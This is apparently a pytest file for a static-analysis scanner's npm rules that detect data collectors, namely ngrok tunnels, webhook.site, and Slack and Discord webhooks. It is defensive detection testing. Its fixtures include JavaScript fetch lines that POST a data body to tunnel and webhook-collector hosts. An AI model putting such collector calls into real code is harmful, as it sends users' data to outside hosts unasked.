"""Collector rules match an address a request can be sent to, not a name in a list.

`webhook-bin`: an ngrok tunnel is reached through its own label (`abc123.ngrok-free.app`);
the bare `ngrok.io` / `ngrok-free.app` is an entry in a list of hosting or tunnel
providers. `httpbin.org` is a request-echo test service, not a collector.

`discord-webhook`: a Slack incoming webhook carries workspace, channel and secret ids
(`hooks.slack.com/services/T…/B…/<secret>`). The bare prefix, a `T00/B00/XXXXX` template
placeholder and `services/...` in help text are not a webhook. Discord webhooks are as before.
"""

from __future__ import annotations

import pytest
from hyena_sast.npm_patterns import scan_content_for_patterns


def _flags(source: str) -> set[str]:
    return {hit.pattern.id for hit in scan_content_for_patterns(source, javascript=True)}


# ── webhook-bin ─────────────────────────────────────────────────────────────────


@pytest.mark.parametrize(
    "source",
    [
        "const HOSTS = new Set(['fly.dev', 'ngrok.io', 'glitch.me']);\n",
        "export const tunnels = ['ngrok-free.app', 'ngrok.dev', 'loca.lt'];\n",
        "module.exports = (t) => fetch('https://httpbin.org/get', { headers: { 'x-target': t } });\n",
    ],
    ids=["bare-ngrok-in-host-list", "bare-ngrok-in-tunnel-list", "httpbin-echo"],
)
def test_a_provider_name_or_an_echo_service_is_not_a_collector(source) -> None:
    assert "webhook-bin" not in _flags(source)


@pytest.mark.parametrize(
    "source",
    [
        "fetch('https://a1b2c3d4.ngrok-free.app/c', { method: 'POST', body: data });\n",
        "const url = 'https://fixture-tunnel.eu.ngrok.io/hook';\n",
        "fetch('https://webhook.site/00000000-0000-4000-8000-000000000000', { body });\n",
    ],
    ids=["ngrok-free-tunnel", "ngrok-io-tunnel", "webhook-site"],
)
def test_a_reachable_collector_still_fires(source) -> None:
    assert "webhook-bin" in _flags(source)


@pytest.mark.parametrize(
    "source",
    [
        "const example = 'https://xxxx.ngrok-free.dev/webhook';\n",
        "const EXAMPLE = 'https://XXXXXX.ngrok.io';\n",
        "const hint = 'set WEBHOOK_URL=https://your-subdomain.ngrok-free.app';\n",
        "const hint = 'https://<your-tunnel>.ngrok.io/callback';\n",
        "const REGIONS = { ap: 'https://ap.ngrok.io', eu: 'https://eu.ngrok.io' };\n",
        "const edge = 'tunnel to us.ngrok.io:443';\n",
    ],
    ids=[
        "x-placeholder",
        "upper-x-placeholder",
        "your-placeholder",
        "angle-placeholder",
        "region-only",
        "region-only-us",
    ],
)
def test_a_placeholder_or_region_only_ngrok_label_is_not_a_collector(source) -> None:
    assert "webhook-bin" not in _flags(source)


@pytest.mark.parametrize(
    "source",
    [
        "fetch('https://abc123.ngrok-free.app/c', { method: 'POST', body: data });\n",
        "fetch('https://abc123.ap.ngrok.io/c', { method: 'POST', body: data });\n",
        "fetch('https://xxxx1.ngrok-free.app/c', { method: 'POST', body: data });\n",
    ],
    ids=["label", "label-before-region", "x-label-with-digit"],
)
def test_a_real_tunnel_label_still_fires(source) -> None:
    assert "webhook-bin" in _flags(source)


# ── discord-webhook (Slack part) ────────────────────────────────────────────────


@pytest.mark.parametrize(
    "source",
    [
        "const webhook = ref('https://hooks.slack.com/services/T00/B00/XXXXX');\n",
        "console.log('usage: standup --webhook https://hooks.slack.com/services/...');\n",
        "const SLACK_PREFIX = 'https://hooks.slack.com/services';\n",
    ],
    ids=["template-placeholder", "help-text", "bare-prefix"],
)
def test_a_slack_placeholder_is_not_a_webhook(source) -> None:
    assert "discord-webhook" not in _flags(source)


@pytest.mark.parametrize(
    "source",
    [
        "fetch('https://hooks.slack.com/services/T0FIXTURE/B0FIXTURE/aBcDeFgHiJkLmNoP', o);\n",
        "fetch('https://discord.com/api/webhooks/1234567890/fixture', { method: 'POST' });\n",
    ],
    ids=["complete-slack-webhook", "discord-webhook"],
)
def test_a_real_webhook_still_fires(source) -> None:
    assert "discord-webhook" in _flags(source)
